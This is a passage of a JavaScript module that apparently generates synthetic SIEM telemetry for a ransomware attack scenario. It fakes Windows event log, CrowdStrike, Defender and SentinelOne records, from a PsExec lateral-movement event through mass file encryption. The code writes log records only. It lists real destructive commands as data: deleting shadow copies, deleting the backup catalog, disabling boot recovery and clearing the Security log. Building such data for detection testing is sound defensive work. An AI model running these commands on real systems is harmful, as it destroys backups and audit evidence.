    ev.push(win(c, t, victim, 4624, 'Audit_Success', { TargetUserName: user, TargetDomainName: 'CORP', LogonType: 3, LogonTypeName: 'Network', IpAddress: c.otherIp, IpPort: c.int(40000, 60000), WorkstationName: patient0, AuthenticationPackageName: 'NTLM' }));
    t += 5000;
    ev.push(c.ev('WinEventLog:System', victim, t, `${fmt(t)} EventCode=7045 ComputerName=${victim} Keywords=Classic ServiceName=PSEXESVC ImagePath=%SystemRoot%\\PSEXESVC.exe ServiceType=user_mode_service StartType=demand_start AccountName=LocalSystem`));
    t += 12000;
    for (const cmd of ['vssadmin.exe delete shadows /all /quiet', 'wbadmin delete catalog -quiet', 'bcdedit /set {default} recoveryenabled no', 'wevtutil cl Security']) {
      t += 3000;
      ev.push(win(c, t, victim, 4688, 'Audit_Success', { SubjectUserName: user, SubjectDomainName: 'CORP', NewProcessName: `C:\\Windows\\System32\\${cmd.split(' ')[0].replace('.exe', '')}.exe`, ParentProcessName: 'C:\\Windows\\PSEXESVC.exe', CommandLine: `"${cmd}"` }));
      ev.push(c.ev('crowdstrike:falcon:json', victim, t, JSON.stringify({ EventType: 'ProcessRollup2', timestamp: t, ComputerName: victim, UserName: user, FileName: cmd.split(' ')[0], FilePath: 'C:\\Windows\\System32', CommandLine: cmd, ParentBaseFileName: 'PSEXESVC.exe', MD5HashData: c.hex(32), SHA256HashData: c.hex(64) })));
    }
    t += 10000;
    for (let i = 0; i < 160; i++) {
      t += c.int(100, 500);
      ev.push(c.ev('crowdstrike:falcon:json', victim, t, JSON.stringify({ EventType: 'PeFileWritten', timestamp: t, ComputerName: victim, UserName: 'SYSTEM', FileName: 'enc.exe', TargetFileName: `D:\\Shares\\Finance\\doc_${pad(i + 1, 3)}.xlsx.locked`, FilePath: 'C:\\ProgramData', MD5HashData: c.hex(32), SHA256HashData: c.hex(64) })));
    }
    ev.push(c.ev('ms:defender:atp', victim, t + 1000, JSON.stringify({ timestamp: iso(t + 1000), computerDnsName: `${victim.toLowerCase()}.corp.local`, alertId: 'da' + c.hex(16), title: 'Ransomware behavior detected in the file system', category: 'Ransomware', severity: 'Critical', status: 'New', mitreTechniques: ['T1486', 'T1490'], relatedUser: { userName: user, domainName: 'CORP' }, detectionSource: 'WindowsDefenderAv' })));
    ev.push(c.ev('sentinelone:activity', victim, t + 1500, JSON.stringify({ createdAt: iso(t + 1500), activityType: 3608, primaryDescription: `Ransomware detected on ${victim}`, data: { computerName: victim, threatName: 'enc.exe', classification: 'Ransomware', mitigationStatus: 'not_mitigated' } })));
    return ev;
  },
});

// ---------------------------------------------------------------- public API
function list() { return SCENARIOS.map(({ name, title, mitre, durationMs }) => ({ name, title, mitre, durationMs })); }
function get(name) { return SCENARIOS.find((s) => s.name === name); }
function names() { return SCENARIOS.map((s) => s.name); }

// Build events for one scenario run that ENDS at endMs (default: now). Returns events sorted by time.
function build(name, opts = {}) {
  const s = get(name);
  if (!s) throw new Error(`unknown scenario "${name}" (known: ${names().join(', ')})`);
  const end = opts.endMs != null ? opts.endMs : Date.now();
  const ctx = makeCtx({ seed: opts.seed, index: opts.index });
  const t0 = end - s.durationMs;
  const events = s.build(ctx, t0).filter((e) => e.time * 1000 <= end + 1000);
  events.sort((a, b) => a.time - b.time);
  return { scenario: s, events, ctx };
}

module.exports = { SCENARIOS, list, get, names, build };
